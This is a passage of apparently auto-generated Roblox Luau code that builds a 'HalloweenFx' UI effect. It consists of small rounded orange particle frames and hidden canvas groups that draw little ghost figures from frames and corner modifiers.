G.UICorner_71.Parent = G.Frame_120

-- Frame_121 (Frame)
G.Frame_121 = Instance.new("Frame")
G.Frame_121.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_121.BackgroundColor3 = Color3.fromRGB(214, 104, 36)
G.Frame_121.BackgroundTransparency = 0.54259622097015381
G.Frame_121.BorderSizePixel = 0
G.Frame_121.Position = UDim2.new(0.8344687819480896, 0, 0.65343397855758667, 0)
G.Frame_121.Size = UDim2.new(0, 3, 0, 3)
G.Frame_121.Parent = G.HalloweenFx

-- UICorner_72 (UICorner)
G.UICorner_72 = Instance.new("UICorner")
G.UICorner_72.CornerRadius = UDim.new(0, 9999)
G.UICorner_72.Parent = G.Frame_121

-- Frame_122 (Frame)
G.Frame_122 = Instance.new("Frame")
G.Frame_122.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_122.BackgroundColor3 = Color3.fromRGB(236, 150, 84)
G.Frame_122.BackgroundTransparency = 0.5390656590461731
G.Frame_122.BorderSizePixel = 0
G.Frame_122.Position = UDim2.new(0.95208394527435303, 0, 0.65847766399383545, 0)
G.Frame_122.Size = UDim2.new(0, 3, 0, 3)
G.Frame_122.Parent = G.HalloweenFx

-- UICorner_73 (UICorner)
G.UICorner_73 = Instance.new("UICorner")
G.UICorner_73.CornerRadius = UDim.new(0, 9999)
G.UICorner_73.Parent = G.Frame_122

-- Frame_123 (Frame)
G.Frame_123 = Instance.new("Frame")
G.Frame_123.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_123.BackgroundColor3 = Color3.fromRGB(236, 150, 84)
G.Frame_123.BackgroundTransparency = 0.88421791791915894
G.Frame_123.BorderSizePixel = 0
G.Frame_123.Position = UDim2.new(0.91748756170272827, 0, 0.16540299355983734, 0)
G.Frame_123.Size = UDim2.new(0, 3, 0, 3)
G.Frame_123.Parent = G.HalloweenFx

-- UICorner_74 (UICorner)
G.UICorner_74 = Instance.new("UICorner")
G.UICorner_74.CornerRadius = UDim.new(0, 9999)
G.UICorner_74.Parent = G.Frame_123

-- Frame_124 (Frame)
G.Frame_124 = Instance.new("Frame")
G.Frame_124.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_124.BackgroundColor3 = Color3.fromRGB(214, 104, 36)
G.Frame_124.BackgroundTransparency = 1
G.Frame_124.BorderSizePixel = 0
G.Frame_124.Position = UDim2.new(0.30404552817344666, 0, -0.032114997506141663, 0)
G.Frame_124.Size = UDim2.new(0, 2, 0, 2)
G.Frame_124.Parent = G.HalloweenFx

-- UICorner_75 (UICorner)
G.UICorner_75 = Instance.new("UICorner")
G.UICorner_75.CornerRadius = UDim.new(0, 9999)
G.UICorner_75.Parent = G.Frame_124

-- Frame_125 (Frame)
G.Frame_125 = Instance.new("Frame")
G.Frame_125.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_125.BackgroundColor3 = Color3.fromRGB(214, 104, 36)
G.Frame_125.BackgroundTransparency = 0.31093117594718933
G.Frame_125.BorderSizePixel = 0
G.Frame_125.Position = UDim2.new(0.098580457270145416, 0, 0.98438400030136108, 0)
G.Frame_125.Size = UDim2.new(0, 2, 0, 2)
G.Frame_125.Parent = G.HalloweenFx

-- UICorner_76 (UICorner)
G.UICorner_76 = Instance.new("UICorner")
G.UICorner_76.CornerRadius = UDim.new(0, 9999)
G.UICorner_76.Parent = G.Frame_125

-- Frame_126 (Frame)
G.Frame_126 = Instance.new("Frame")
G.Frame_126.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_126.BackgroundColor3 = Color3.fromRGB(214, 104, 36)
G.Frame_126.BackgroundTransparency = 0.46838283538818359
G.Frame_126.BorderSizePixel = 0
G.Frame_126.Position = UDim2.new(0.63676774501800537, 0, 0.75945305824279785, 0)
G.Frame_126.Size = UDim2.new(0, 2, 0, 2)
G.Frame_126.Parent = G.HalloweenFx

-- UICorner_77 (UICorner)
G.UICorner_77 = Instance.new("UICorner")
G.UICorner_77.CornerRadius = UDim.new(0, 9999)
G.UICorner_77.Parent = G.Frame_126

-- Frame_127 (Frame)
G.Frame_127 = Instance.new("Frame")
G.Frame_127.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_127.BackgroundColor3 = Color3.fromRGB(236, 150, 84)
G.Frame_127.BackgroundTransparency = 0.64116007089614868
G.Frame_127.BorderSizePixel = 0
G.Frame_127.Position = UDim2.new(0.074237734079360962, 0, 0.51262849569320679, 0)
G.Frame_127.Size = UDim2.new(0, 3, 0, 3)
G.Frame_127.Parent = G.HalloweenFx

-- UICorner_78 (UICorner)
G.UICorner_78 = Instance.new("UICorner")
G.UICorner_78.CornerRadius = UDim.new(0, 9999)
G.UICorner_78.Parent = G.Frame_127

-- Frame_128 (Frame)
G.Frame_128 = Instance.new("Frame")
G.Frame_128.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_128.BackgroundColor3 = Color3.fromRGB(236, 150, 84)
G.Frame_128.BackgroundTransparency = 0.67719364166259766
G.Frame_128.BorderSizePixel = 0
G.Frame_128.Position = UDim2.new(0.81528180837631226, 0, 0.46115195751190186, 0)
G.Frame_128.Size = UDim2.new(0, 3, 0, 3)
G.Frame_128.Parent = G.HalloweenFx

-- UICorner_79 (UICorner)
G.UICorner_79 = Instance.new("UICorner")
G.UICorner_79.CornerRadius = UDim.new(0, 9999)
G.UICorner_79.Parent = G.Frame_128

-- Frame_129 (Frame)
G.Frame_129 = Instance.new("Frame")
G.Frame_129.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_129.BackgroundColor3 = Color3.fromRGB(236, 150, 84)
G.Frame_129.BackgroundTransparency = 0.85606527328491211
G.Frame_129.BorderSizePixel = 0
G.Frame_129.Position = UDim2.new(0.10141698271036148, 0, 0.20562100410461426, 0)
G.Frame_129.Size = UDim2.new(0, 3, 0, 3)
G.Frame_129.Parent = G.HalloweenFx

-- UICorner_80 (UICorner)
G.UICorner_80 = Instance.new("UICorner")
G.UICorner_80.CornerRadius = UDim.new(0, 9999)
G.UICorner_80.Parent = G.Frame_129

-- Frame_130 (Frame)
G.Frame_130 = Instance.new("Frame")
G.Frame_130.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_130.BackgroundColor3 = Color3.fromRGB(214, 104, 36)
G.Frame_130.BackgroundTransparency = 0.61326509714126587
G.Frame_130.BorderSizePixel = 0
G.Frame_130.Position = UDim2.new(0.52334296703338623, 0, 0.5524783730506897, 0)
G.Frame_130.Size = UDim2.new(0, 3, 0, 3)
G.Frame_130.Parent = G.HalloweenFx

-- UICorner_81 (UICorner)
G.UICorner_81 = Instance.new("UICorner")
G.UICorner_81.CornerRadius = UDim.new(0, 9999)
G.UICorner_81.Parent = G.Frame_130

-- Frame_131 (Frame)
G.Frame_131 = Instance.new("Frame")
G.Frame_131.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_131.BackgroundColor3 = Color3.fromRGB(236, 150, 84)
G.Frame_131.BackgroundTransparency = 0.71220016479492188
G.Frame_131.BorderSizePixel = 0
G.Frame_131.Position = UDim2.new(0.12827582657337189, 0, 0.41114264726638794, 0)
G.Frame_131.Size = UDim2.new(0, 2, 0, 2)
G.Frame_131.Parent = G.HalloweenFx

-- UICorner_82 (UICorner)
G.UICorner_82 = Instance.new("UICorner")
G.UICorner_82.CornerRadius = UDim.new(0, 9999)
G.UICorner_82.Parent = G.Frame_131

-- CanvasGroup (CanvasGroup)
G.CanvasGroup = Instance.new("CanvasGroup")
G.CanvasGroup.AnchorPoint = Vector2.new(0.5, 0.5)
G.CanvasGroup.BackgroundTransparency = 1
G.CanvasGroup.Position = UDim2.new(0, 92, 0, 100)
G.CanvasGroup.Rotation = 3.9361538887023926
G.CanvasGroup.Size = UDim2.new(0, 40, 0, 46)
G.CanvasGroup.Visible = false
G.CanvasGroup.ZIndex = 2
G.CanvasGroup.GroupTransparency = 0.99963599443435669
G.CanvasGroup.Parent = G.HalloweenFx

-- UIScale_7 (UIScale)
G.UIScale_7 = Instance.new("UIScale")
G.UIScale_7.Scale = 0.89999997615814209
G.UIScale_7.Parent = G.CanvasGroup

-- Frame_132 (Frame)
G.Frame_132 = Instance.new("Frame")
G.Frame_132.BackgroundColor3 = Color3.fromRGB(176, 186, 236)
G.Frame_132.BackgroundTransparency = 0.86000001430511475
G.Frame_132.BorderSizePixel = 0
G.Frame_132.Position = UDim2.new(0, 2, 0, 3)
G.Frame_132.Size = UDim2.new(0, 36, 0, 36)
G.Frame_132.Parent = G.CanvasGroup

-- UICorner_83 (UICorner)
G.UICorner_83 = Instance.new("UICorner")
G.UICorner_83.CornerRadius = UDim.new(0, 9999)
G.UICorner_83.Parent = G.Frame_132

-- Frame_133 (Frame)
G.Frame_133 = Instance.new("Frame")
G.Frame_133.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_133.BorderSizePixel = 0
G.Frame_133.Position = UDim2.new(0, 9, 0, 7)
G.Frame_133.Size = UDim2.new(0, 22, 0, 26)
G.Frame_133.ZIndex = 2
G.Frame_133.Parent = G.CanvasGroup

-- UICorner_84 (UICorner)
G.UICorner_84 = Instance.new("UICorner")
G.UICorner_84.CornerRadius = UDim.new(0, 11)
G.UICorner_84.Parent = G.Frame_133

-- Frame_134 (Frame)
G.Frame_134 = Instance.new("Frame")
G.Frame_134.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_134.BorderSizePixel = 0
G.Frame_134.Position = UDim2.new(0, 9, 0, 26)
G.Frame_134.Size = UDim2.new(0, 6, 0, 7)
G.Frame_134.ZIndex = 2
G.Frame_134.Parent = G.CanvasGroup

-- UICorner_85 (UICorner)
G.UICorner_85 = Instance.new("UICorner")
G.UICorner_85.CornerRadius = UDim.new(0, 9999)
G.UICorner_85.Parent = G.Frame_134

-- Frame_135 (Frame)
G.Frame_135 = Instance.new("Frame")
G.Frame_135.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_135.BorderSizePixel = 0
G.Frame_135.Position = UDim2.new(0, 14, 0, 28)
G.Frame_135.Size = UDim2.new(0, 6, 0, 7)
G.Frame_135.ZIndex = 2
G.Frame_135.Parent = G.CanvasGroup

-- UICorner_86 (UICorner)
G.UICorner_86 = Instance.new("UICorner")
G.UICorner_86.CornerRadius = UDim.new(0, 9999)
G.UICorner_86.Parent = G.Frame_135

-- Frame_136 (Frame)
G.Frame_136 = Instance.new("Frame")
G.Frame_136.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_136.BorderSizePixel = 0
G.Frame_136.Position = UDim2.new(0, 19, 0, 29)
G.Frame_136.Size = UDim2.new(0, 6, 0, 7)
G.Frame_136.ZIndex = 2
G.Frame_136.Parent = G.CanvasGroup

-- UICorner_87 (UICorner)
G.UICorner_87 = Instance.new("UICorner")
G.UICorner_87.CornerRadius = UDim.new(0, 9999)
G.UICorner_87.Parent = G.Frame_136

-- Frame_137 (Frame)
G.Frame_137 = Instance.new("Frame")
G.Frame_137.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_137.BorderSizePixel = 0
G.Frame_137.Position = UDim2.new(0, 24, 0, 27)
G.Frame_137.Size = UDim2.new(0, 6, 0, 7)
G.Frame_137.ZIndex = 2
G.Frame_137.Parent = G.CanvasGroup

-- UICorner_88 (UICorner)
G.UICorner_88 = Instance.new("UICorner")
G.UICorner_88.CornerRadius = UDim.new(0, 9999)
G.UICorner_88.Parent = G.Frame_137

-- Frame_138 (Frame)
G.Frame_138 = Instance.new("Frame")
G.Frame_138.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_138.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_138.BorderSizePixel = 0
G.Frame_138.Position = UDim2.new(0, 8, 0, 20)
G.Frame_138.Rotation = -33.583896636962891
G.Frame_138.Size = UDim2.new(0, 8, 0, 4)
G.Frame_138.ZIndex = 2
G.Frame_138.Parent = G.CanvasGroup

-- UICorner_89 (UICorner)
G.UICorner_89 = Instance.new("UICorner")
G.UICorner_89.CornerRadius = UDim.new(0, 9999)
G.UICorner_89.Parent = G.Frame_138

-- Frame_139 (Frame)
G.Frame_139 = Instance.new("Frame")
G.Frame_139.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_139.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_139.BorderSizePixel = 0
G.Frame_139.Position = UDim2.new(0, 32, 0, 20)
G.Frame_139.Rotation = 33.583896636962891
G.Frame_139.Size = UDim2.new(0, 8, 0, 4)
G.Frame_139.ZIndex = 2
G.Frame_139.Parent = G.CanvasGroup

-- UICorner_90 (UICorner)
G.UICorner_90 = Instance.new("UICorner")
G.UICorner_90.CornerRadius = UDim.new(0, 9999)
G.UICorner_90.Parent = G.Frame_139

-- Frame_140 (Frame)
G.Frame_140 = Instance.new("Frame")
G.Frame_140.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_140.BorderSizePixel = 0
G.Frame_140.Position = UDim2.new(0, 14, 0, 13)
G.Frame_140.Size = UDim2.new(0, 4, 0, 6)
G.Frame_140.ZIndex = 3
G.Frame_140.Parent = G.CanvasGroup

-- UICorner_91 (UICorner)
G.UICorner_91 = Instance.new("UICorner")
G.UICorner_91.CornerRadius = UDim.new(0, 9999)
G.UICorner_91.Parent = G.Frame_140

-- Frame_141 (Frame)
G.Frame_141 = Instance.new("Frame")
G.Frame_141.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_141.BorderSizePixel = 0
G.Frame_141.Position = UDim2.new(0, 22, 0, 13)
G.Frame_141.Size = UDim2.new(0, 4, 0, 6)
G.Frame_141.ZIndex = 3
G.Frame_141.Parent = G.CanvasGroup

-- UICorner_92 (UICorner)
G.UICorner_92 = Instance.new("UICorner")
G.UICorner_92.CornerRadius = UDim.new(0, 9999)
G.UICorner_92.Parent = G.Frame_141

-- Frame_142 (Frame)
G.Frame_142 = Instance.new("Frame")
G.Frame_142.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_142.BorderSizePixel = 0
G.Frame_142.Position = UDim2.new(0, 18, 0, 22)
G.Frame_142.Size = UDim2.new(0, 4, 0, 4)
G.Frame_142.ZIndex = 3
G.Frame_142.Parent = G.CanvasGroup

-- UICorner_93 (UICorner)
G.UICorner_93 = Instance.new("UICorner")
G.UICorner_93.CornerRadius = UDim.new(0, 9999)
G.UICorner_93.Parent = G.Frame_142

-- CanvasGroup_2 (CanvasGroup)
G.CanvasGroup_2 = Instance.new("CanvasGroup")
G.CanvasGroup_2.AnchorPoint = Vector2.new(0.5, 0.5)
G.CanvasGroup_2.BackgroundTransparency = 1
G.CanvasGroup_2.Size = UDim2.new(0, 40, 0, 46)
G.CanvasGroup_2.Visible = false
G.CanvasGroup_2.ZIndex = 4
G.CanvasGroup_2.GroupTransparency = 1
G.CanvasGroup_2.Parent = G.HalloweenFx

-- UIScale_8 (UIScale)
G.UIScale_8 = Instance.new("UIScale")
G.UIScale_8.Parent = G.CanvasGroup_2

-- Frame_143 (Frame)
G.Frame_143 = Instance.new("Frame")
G.Frame_143.BackgroundColor3 = Color3.fromRGB(176, 186, 236)
G.Frame_143.BackgroundTransparency = 0.86000001430511475
G.Frame_143.BorderSizePixel = 0
G.Frame_143.Position = UDim2.new(0, 2, 0, 3)
G.Frame_143.Size = UDim2.new(0, 36, 0, 36)
G.Frame_143.Parent = G.CanvasGroup_2

-- UICorner_94 (UICorner)
G.UICorner_94 = Instance.new("UICorner")
G.UICorner_94.CornerRadius = UDim.new(0, 9999)
G.UICorner_94.Parent = G.Frame_143

-- Frame_144 (Frame)
G.Frame_144 = Instance.new("Frame")
G.Frame_144.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_144.BorderSizePixel = 0
G.Frame_144.Position = UDim2.new(0, 9, 0, 7)
G.Frame_144.Size = UDim2.new(0, 22, 0, 26)
G.Frame_144.ZIndex = 2
G.Frame_144.Parent = G.CanvasGroup_2

-- UICorner_95 (UICorner)
G.UICorner_95 = Instance.new("UICorner")
G.UICorner_95.CornerRadius = UDim.new(0, 11)
G.UICorner_95.Parent = G.Frame_144

-- Frame_145 (Frame)
G.Frame_145 = Instance.new("Frame")
G.Frame_145.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_145.BorderSizePixel = 0
G.Frame_145.Position = UDim2.new(0, 9, 0, 28)
G.Frame_145.Size = UDim2.new(0, 6, 0, 7)
G.Frame_145.ZIndex = 2
G.Frame_145.Parent = G.CanvasGroup_2

-- UICorner_96 (UICorner)
G.UICorner_96 = Instance.new("UICorner")
G.UICorner_96.CornerRadius = UDim.new(0, 9999)
G.UICorner_96.Parent = G.Frame_145

-- Frame_146 (Frame)
G.Frame_146 = Instance.new("Frame")
G.Frame_146.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_146.BorderSizePixel = 0
G.Frame_146.Position = UDim2.new(0, 14, 0, 28)
G.Frame_146.Size = UDim2.new(0, 6, 0, 7)
G.Frame_146.ZIndex = 2
G.Frame_146.Parent = G.CanvasGroup_2

-- UICorner_97 (UICorner)
G.UICorner_97 = Instance.new("UICorner")
G.UICorner_97.CornerRadius = UDim.new(0, 9999)
G.UICorner_97.Parent = G.Frame_146

-- Frame_147 (Frame)
G.Frame_147 = Instance.new("Frame")
G.Frame_147.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_147.BorderSizePixel = 0
G.Frame_147.Position = UDim2.new(0, 19, 0, 28)
G.Frame_147.Size = UDim2.new(0, 6, 0, 7)
G.Frame_147.ZIndex = 2
G.Frame_147.Parent = G.CanvasGroup_2

-- UICorner_98 (UICorner)
G.UICorner_98 = Instance.new("UICorner")
G.UICorner_98.CornerRadius = UDim.new(0, 9999)
G.UICorner_98.Parent = G.Frame_147

-- Frame_148 (Frame)
G.Frame_148 = Instance.new("Frame")
G.Frame_148.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_148.BorderSizePixel = 0
G.Frame_148.Position = UDim2.new(0, 24, 0, 28)
G.Frame_148.Size = UDim2.new(0, 6, 0, 7)
G.Frame_148.ZIndex = 2
G.Frame_148.Parent = G.CanvasGroup_2

-- UICorner_99 (UICorner)
G.UICorner_99 = Instance.new("UICorner")
G.UICorner_99.CornerRadius = UDim.new(0, 9999)
G.UICorner_99.Parent = G.Frame_148

-- Frame_149 (Frame)
G.Frame_149 = Instance.new("Frame")
G.Frame_149.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_149.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_149.BorderSizePixel = 0
G.Frame_149.Position = UDim2.new(0, 8, 0, 20)
G.Frame_149.Size = UDim2.new(0, 8, 0, 4)
G.Frame_149.ZIndex = 2
G.Frame_149.Parent = G.CanvasGroup_2

-- UICorner_100 (UICorner)
G.UICorner_100 = Instance.new("UICorner")
G.UICorner_100.CornerRadius = UDim.new(0, 9999)
G.UICorner_100.Parent = G.Frame_149

-- Frame_150 (Frame)
G.Frame_150 = Instance.new("Frame")
G.Frame_150.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_150.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_150.BorderSizePixel = 0
G.Frame_150.Position = UDim2.new(0, 32, 0, 20)
G.Frame_150.Size = UDim2.new(0, 8, 0, 4)
G.Frame_150.ZIndex = 2
G.Frame_150.Parent = G.CanvasGroup_2

-- UICorner_101 (UICorner)
G.UICorner_101 = Instance.new("UICorner")
G.UICorner_101.CornerRadius = UDim.new(0, 9999)
G.UICorner_101.Parent = G.Frame_150

-- Frame_151 (Frame)
G.Frame_151 = Instance.new("Frame")
G.Frame_151.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_151.BorderSizePixel = 0
G.Frame_151.Position = UDim2.new(0, 14, 0, 13)
G.Frame_151.Size = UDim2.new(0, 4, 0, 6)
G.Frame_151.ZIndex = 3
G.Frame_151.Parent = G.CanvasGroup_2

-- UICorner_102 (UICorner)
G.UICorner_102 = Instance.new("UICorner")
G.UICorner_102.CornerRadius = UDim.new(0, 9999)
G.UICorner_102.Parent = G.Frame_151

-- Frame_152 (Frame)
G.Frame_152 = Instance.new("Frame")
G.Frame_152.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_152.BorderSizePixel = 0
G.Frame_152.Position = UDim2.new(0, 22, 0, 13)
G.Frame_152.Size = UDim2.new(0, 4, 0, 6)
G.Frame_152.ZIndex = 3
G.Frame_152.Parent = G.CanvasGroup_2

-- UICorner_103 (UICorner)
G.UICorner_103 = Instance.new("UICorner")
G.UICorner_103.CornerRadius = UDim.new(0, 9999)
G.UICorner_103.Parent = G.Frame_152

-- Frame_153 (Frame)
G.Frame_153 = Instance.new("Frame")
G.Frame_153.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_153.BorderSizePixel = 0
G.Frame_153.Position = UDim2.new(0, 18, 0, 22)
G.Frame_153.Size = UDim2.new(0, 4, 0, 4)
G.Frame_153.ZIndex = 3
G.Frame_153.Parent = G.CanvasGroup_2

-- UICorner_104 (UICorner)
G.UICorner_104 = Instance.new("UICorner")
G.UICorner_104.CornerRadius = UDim.new(0, 9999)
G.UICorner_104.Parent = G.Frame_153

-- CanvasGroup_3 (CanvasGroup)
G.CanvasGroup_3 = Instance.new("CanvasGroup")
G.CanvasGroup_3.AnchorPoint = Vector2.new(0.5, 0.5)
G.CanvasGroup_3.BackgroundTransparency = 1
G.CanvasGroup_3.Size = UDim2.new(0, 40, 0, 46)
G.CanvasGroup_3.Visible = false
G.CanvasGroup_3.ZIndex = 4
G.CanvasGroup_3.GroupTransparency = 1
G.CanvasGroup_3.Parent = G.HalloweenFx

-- UIScale_9 (UIScale)
G.UIScale_9 = Instance.new("UIScale")
G.UIScale_9.Parent = G.CanvasGroup_3

-- Frame_154 (Frame)
G.Frame_154 = Instance.new("Frame")
G.Frame_154.BackgroundColor3 = Color3.fromRGB(176, 186, 236)
G.Frame_154.BackgroundTransparency = 0.86000001430511475
G.Frame_154.BorderSizePixel = 0
G.Frame_154.Position = UDim2.new(0, 2, 0, 3)
G.Frame_154.Size = UDim2.new(0, 36, 0, 36)
G.Frame_154.Parent = G.CanvasGroup_3

-- UICorner_105 (UICorner)
G.UICorner_105 = Instance.new("UICorner")
G.UICorner_105.CornerRadius = UDim.new(0, 9999)
G.UICorner_105.Parent = G.Frame_154

-- Frame_155 (Frame)
G.Frame_155 = Instance.new("Frame")
G.Frame_155.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_155.BorderSizePixel = 0
G.Frame_155.Position = UDim2.new(0, 9, 0, 7)
G.Frame_155.Size = UDim2.new(0, 22, 0, 26)
G.Frame_155.ZIndex = 2
G.Frame_155.Parent = G.CanvasGroup_3

-- UICorner_106 (UICorner)
G.UICorner_106 = Instance.new("UICorner")
G.UICorner_106.CornerRadius = UDim.new(0, 11)
G.UICorner_106.Parent = G.Frame_155

-- Frame_156 (Frame)
G.Frame_156 = Instance.new("Frame")
G.Frame_156.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_156.BorderSizePixel = 0
G.Frame_156.Position = UDim2.new(0, 9, 0, 28)
G.Frame_156.Size = UDim2.new(0, 6, 0, 7)
G.Frame_156.ZIndex = 2
G.Frame_156.Parent = G.CanvasGroup_3

-- UICorner_107 (UICorner)
G.UICorner_107 = Instance.new("UICorner")
G.UICorner_107.CornerRadius = UDim.new(0, 9999)
G.UICorner_107.Parent = G.Frame_156

-- Frame_157 (Frame)
G.Frame_157 = Instance.new("Frame")
G.Frame_157.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_157.BorderSizePixel = 0
G.Frame_157.Position = UDim2.new(0, 14, 0, 28)
G.Frame_157.Size = UDim2.new(0, 6, 0, 7)
G.Frame_157.ZIndex = 2
G.Frame_157.Parent = G.CanvasGroup_3

-- UICorner_108 (UICorner)
G.UICorner_108 = Instance.new("UICorner")
G.UICorner_108.CornerRadius = UDim.new(0, 9999)
G.UICorner_108.Parent = G.Frame_157

-- Frame_158 (Frame)
G.Frame_158 = Instance.new("Frame")
G.Frame_158.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_158.BorderSizePixel = 0
G.Frame_158.Position = UDim2.new(0, 19, 0, 28)
G.Frame_158.Size = UDim2.new(0, 6, 0, 7)
G.Frame_158.ZIndex = 2
G.Frame_158.Parent = G.CanvasGroup_3

-- UICorner_109 (UICorner)
G.UICorner_109 = Instance.new("UICorner")
G.UICorner_109.CornerRadius = UDim.new(0, 9999)
G.UICorner_109.Parent = G.Frame_158

-- Frame_159 (Frame)
G.Frame_159 = Instance.new("Frame")
G.Frame_159.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_159.BorderSizePixel = 0
G.Frame_159.Position = UDim2.new(0, 24, 0, 28)
G.Frame_159.Size = UDim2.new(0, 6, 0, 7)
G.Frame_159.ZIndex = 2
G.Frame_159.Parent = G.CanvasGroup_3

-- UICorner_110 (UICorner)
G.UICorner_110 = Instance.new("UICorner")
G.UICorner_110.CornerRadius = UDim.new(0, 9999)
G.UICorner_110.Parent = G.Frame_159

-- Frame_160 (Frame)
G.Frame_160 = Instance.new("Frame")
G.Frame_160.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_160.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_160.BorderSizePixel = 0
G.Frame_160.Position = UDim2.new(0, 8, 0, 20)
G.Frame_160.Size = UDim2.new(0, 8, 0, 4)
G.Frame_160.ZIndex = 2
G.Frame_160.Parent = G.CanvasGroup_3

-- UICorner_111 (UICorner)
G.UICorner_111 = Instance.new("UICorner")
G.UICorner_111.CornerRadius = UDim.new(0, 9999)
G.UICorner_111.Parent = G.Frame_160

-- Frame_161 (Frame)
G.Frame_161 = Instance.new("Frame")
G.Frame_161.AnchorPoint = Vector2.new(0.5, 0.5)
G.Frame_161.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_161.BorderSizePixel = 0
G.Frame_161.Position = UDim2.new(0, 32, 0, 20)
G.Frame_161.Size = UDim2.new(0, 8, 0, 4)
G.Frame_161.ZIndex = 2
G.Frame_161.Parent = G.CanvasGroup_3

-- UICorner_112 (UICorner)
G.UICorner_112 = Instance.new("UICorner")
G.UICorner_112.CornerRadius = UDim.new(0, 9999)
G.UICorner_112.Parent = G.Frame_161

-- Frame_162 (Frame)
G.Frame_162 = Instance.new("Frame")
G.Frame_162.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_162.BorderSizePixel = 0
G.Frame_162.Position = UDim2.new(0, 14, 0, 13)
G.Frame_162.Size = UDim2.new(0, 4, 0, 6)
G.Frame_162.ZIndex = 3
G.Frame_162.Parent = G.CanvasGroup_3

-- UICorner_113 (UICorner)
G.UICorner_113 = Instance.new("UICorner")
G.UICorner_113.CornerRadius = UDim.new(0, 9999)
G.UICorner_113.Parent = G.Frame_162

-- Frame_163 (Frame)
G.Frame_163 = Instance.new("Frame")
G.Frame_163.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_163.BorderSizePixel = 0
G.Frame_163.Position = UDim2.new(0, 22, 0, 13)
G.Frame_163.Size = UDim2.new(0, 4, 0, 6)
G.Frame_163.ZIndex = 3
G.Frame_163.Parent = G.CanvasGroup_3

-- UICorner_114 (UICorner)
G.UICorner_114 = Instance.new("UICorner")
G.UICorner_114.CornerRadius = UDim.new(0, 9999)
G.UICorner_114.Parent = G.Frame_163

-- Frame_164 (Frame)
G.Frame_164 = Instance.new("Frame")
G.Frame_164.BackgroundColor3 = Color3.fromRGB(7, 4, 11)
G.Frame_164.BorderSizePixel = 0
G.Frame_164.Position = UDim2.new(0, 18, 0, 22)
G.Frame_164.Size = UDim2.new(0, 4, 0, 4)
G.Frame_164.ZIndex = 3
G.Frame_164.Parent = G.CanvasGroup_3

-- UICorner_115 (UICorner)
G.UICorner_115 = Instance.new("UICorner")
G.UICorner_115.CornerRadius = UDim.new(0, 9999)
G.UICorner_115.Parent = G.Frame_164

-- CanvasGroup_4 (CanvasGroup)
G.CanvasGroup_4 = Instance.new("CanvasGroup")
G.CanvasGroup_4.AnchorPoint = Vector2.new(0.5, 0.5)
G.CanvasGroup_4.BackgroundTransparency = 1
G.CanvasGroup_4.Size = UDim2.new(0, 40, 0, 46)
G.CanvasGroup_4.Visible = false
G.CanvasGroup_4.ZIndex = 4
G.CanvasGroup_4.GroupTransparency = 1
G.CanvasGroup_4.Parent = G.HalloweenFx

-- UIScale_10 (UIScale)
G.UIScale_10 = Instance.new("UIScale")
G.UIScale_10.Parent = G.CanvasGroup_4

-- Frame_165 (Frame)
G.Frame_165 = Instance.new("Frame")
G.Frame_165.BackgroundColor3 = Color3.fromRGB(176, 186, 236)
G.Frame_165.BackgroundTransparency = 0.86000001430511475
G.Frame_165.BorderSizePixel = 0
G.Frame_165.Position = UDim2.new(0, 2, 0, 3)
G.Frame_165.Size = UDim2.new(0, 36, 0, 36)
G.Frame_165.Parent = G.CanvasGroup_4

-- UICorner_116 (UICorner)
G.UICorner_116 = Instance.new("UICorner")
G.UICorner_116.CornerRadius = UDim.new(0, 9999)
G.UICorner_116.Parent = G.Frame_165

-- Frame_166 (Frame)
G.Frame_166 = Instance.new("Frame")
G.Frame_166.BackgroundColor3 = Color3.fromRGB(226, 222, 240)
G.Frame_166.BorderSizePixel = 0
G.Frame_166.Position = UDim2.new(0, 9, 0, 7)
G.Frame_166.Size = UDim2.new(0, 22, 0, 26)
G.Frame_166.ZIndex = 2
G.Frame_166.Parent = G.CanvasGroup_4

-- UICorner_117 (UICorner)
G.UICorner_117 = Instance.new("UICorner")
